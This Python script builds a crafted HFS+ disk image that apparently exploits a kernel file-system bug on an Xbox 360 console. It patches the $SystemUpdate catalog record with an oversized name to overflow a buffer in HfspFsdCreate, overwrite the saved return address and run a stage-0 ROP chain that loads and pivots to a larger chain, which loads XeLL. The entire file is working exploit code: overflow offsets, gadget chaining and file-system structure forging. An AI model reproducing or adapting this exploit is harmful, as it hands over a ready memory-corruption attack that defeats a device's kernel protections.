"""Build and patch the HFS+ exploit image."""

import os
import struct
import subprocess

from gadgets import *
import iptv

# The USB chain occupies a dedicated physical window.
CHAIN_PHYS = 0x04000000
CHAIN_BASE = iptv.PHYS_WINDOW + CHAIN_PHYS
KERNEL_SYSUPDATE_PATH = 0x8004090C
OVERFLOW_SAVED_LR_OFF = 0x25A
OVERFLOW_STAGE_OFF = 0x262
OVERFLOW_LENGTH = 0x800
CHAIN_SCRATCH_SIZE = 0x8000


def chain_start_offset(file_path=iptv.XELL_PATH):
    """Return the ROP chain offset within the USB chain blob."""
    data_bytes, _ = iptv.build_data_segment(0, file_path)
    return len(data_bytes) + CHAIN_SCRATCH_SIZE + 8


CHAIN_START_OFF = chain_start_offset()
CHAIN_START = CHAIN_BASE + CHAIN_START_OFF


def build_chain(mfg_mode=False):
    data, rop = iptv.build_data_and_chain(CHAIN_BASE, mfg_mode=mfg_mode)
    landing = struct.pack(">II", GADGETS["rest31"], 0)
    chain = data + b"\x00" * CHAIN_SCRATCH_SIZE + landing + rop
    if chain[CHAIN_START_OFF - 8 : CHAIN_START_OFF - 4] != struct.pack(
        ">I", GADGETS["rest31"]
    ):
        raise RuntimeError(f"chain pivot pair is not at {CHAIN_START_OFF - 8:#x}")
    return chain


def build_stage0():
    b = iptv.Builder()
    m_call_func(
        b,
        FUNCS["MmAllocatePhysicalMemoryEx"],
        r3=1,
        r4=0x10000,
        r5=iptv.PAGE_LARGE_PROTECT,
        r6=CHAIN_PHYS,
        r7=CHAIN_PHYS + 0x10000,
        r8=0x1000,
    )
    m_call_func(
        b,
        FUNCS["XeKeysReadFile"],
        r3=KERNEL_SYSUPDATE_PATH,
        r4=CHAIN_BASE,
        r5=0x10000,
        r6=0,
        r7=0,
    )
    m_call_func(b, GADGETS["pivot"], r8=0x9030)
    b.add(CHAIN_START)
    return b.to_bytes()


def build_overflow_payload():
    # HfspFsdCreate saved LR and stage-0 offsets from the name buffer.
    stage = build_stage0()
    payload = bytearray(OVERFLOW_LENGTH)
    payload[OVERFLOW_SAVED_LR_OFF : OVERFLOW_SAVED_LR_OFF + 4] = struct.pack(
        ">I", GADGETS["rest31"]
    )
    payload[OVERFLOW_STAGE_OFF : OVERFLOW_STAGE_OFF + len(stage)] = stage
    if OVERFLOW_STAGE_OFF + len(stage) > OVERFLOW_LENGTH:
        raise RuntimeError("stage-0 does not fit in the HFS+ record")
    return bytes(payload)


def make_volume(work, chain, xell):
    """Create the HFS+ volume with xell and the chain blob."""
    vol = os.path.join(work, "vol.img")
    subprocess.run(["truncate", "-s", "30M", vol], check=True)
    subprocess.run(
        ["mkfs.hfsplus", "-v", "IPTV", vol], check=True, stdout=subprocess.DEVNULL
    )
    chain_file = os.path.join(work, "chain.bin")
    with open(chain_file, "wb") as f:
        f.write(chain)
    env = {
        **os.environ,
        "LIBGUESTFS_BACKEND": os.environ.get("LIBGUESTFS_BACKEND", "direct"),
    }
    subprocess.run(
        [
            "guestfish",
            "--rw",
            "-a",
            vol,
            "-m",
            "/dev/sda",
            "upload",
            xell,
            "/xell-2f.bin",
            ":",
            "mkdir-p",
            "/$SystemUpdate",
            ":",
            "upload",
            chain_file,
            "/$SystemUpdate/systemupdate2pre.xex",
        ],
        check=True,
        env=env,
    )
    return vol


def patch_catalog(vol, payload):
    """Patch the $SystemUpdate thread record with the overflow payload."""
    with open(vol, "rb") as f:
        data = bytearray(f.read())
    volume_header = 1024
    be = lambda o, n: int.from_bytes(
        data[volume_header + o : volume_header + o + n], "big"
    )
    block_size = be(0x28, 4)
    cat_start = be(0x110 + 16, 4)
    cat_blocks = be(0x110 + 20, 4)
    if cat_blocks < 2:
        raise RuntimeError("catalog fork is too small")

    node0_off = cat_start * block_size
    leaf_off = node0_off + block_size
    leaf = bytearray(data[leaf_off : leaf_off + block_size])
    record_count = int.from_bytes(leaf[10:12], "big")
    pf = lambda o, n: int.from_bytes(leaf[o : o + n], "big")

    def table_entry(i):
        return int.from_bytes(
            leaf[block_size - 2 * (i + 1) : block_size - 2 * i], "big"
        )

    offsets = [table_entry(i) for i in range(record_count)]
    free_off = table_entry(record_count)

    records = []
    for index, off in enumerate(offsets):
        key_len = pf(off, 2)
        parent = pf(off + 2, 4)
        name_len = pf(off + 6, 2)
        name = leaf[off + 8 : off + 8 + 2 * name_len].decode("utf-16-be", "replace")
        data_off = off + 2 + key_len
        rtype = pf(data_off, 2)
        records.append((index, off, data_off, parent, name, rtype))

    folder = next(r for r in records if r[5] == 1 and r[4] == "$SystemUpdate")
    cnid = pf(folder[2] + 8, 4)
    victim = next(r for r in records if r[3] == cnid and r[5] == 3)
    vindex, voff, data_off = victim[0], victim[1], victim[2]

    name_off = data_off + 10
    # Move records after the victim past the oversized name.
    moved = []
    for i in range(vindex + 1, record_count):
        start = offsets[i]
        end = offsets[i + 1] if i + 1 < record_count else free_off
        moved.append((i, bytes(leaf[start:end])))

    struct.pack_into(">H", leaf, data_off, 3)  # folder thread
    struct.pack_into(">H", leaf, data_off + 2, 0)  # reserved
    struct.pack_into(">I", leaf, data_off + 4, cnid)  # parent
    struct.pack_into(">H", leaf, data_off + 8, 0x400)  # oversized name
    leaf[name_off : name_off + len(payload)] = payload

    new_pos = (name_off + len(payload) + 1) & ~1
    table_start = block_size - 2 * (record_count + 1)
    for i, rec in moved:
        if new_pos + len(rec) > table_start:
            raise RuntimeError("moved catalog records do not fit in leaf")
        leaf[new_pos : new_pos + len(rec)] = rec
        struct.pack_into(">H", leaf, block_size - 2 * (i + 1), new_pos)
        new_pos += len(rec)
    struct.pack_into(">H", leaf, block_size - 2 * (record_count + 1), new_pos)
    data[leaf_off : leaf_off + block_size] = leaf
    with open(vol, "wb") as f:
        f.write(data)
    print(f"patched $SystemUpdate CNID {cnid} thread record at leaf offset {voff:#x}")


def wrap_mbr(vol, out):
    """Wrap the volume in a 32 MiB MBR disk image."""
    with open(vol, "rb") as f:
        data = f.read()
    sector = 512
    start_lba = 2048
    total_lba = 65536
    image = bytearray(total_lba * sector)
    mbr = bytearray(sector)
    entry = bytearray(16)
    entry[4] = 0xAF
    struct.pack_into("<I", entry, 8, start_lba)
    struct.pack_into("<I", entry, 12, len(data) // sector)
    mbr[0x1BE:0x1CE] = entry
    mbr[0x1FE:0x200] = b"\x55\xaa"
    image[:sector] = mbr
    image[start_lba * sector : start_lba * sector + len(data)] = data
    with open(out, "wb") as f:
        f.write(image)
    print(f"wrote {out} ({len(image)} bytes)")
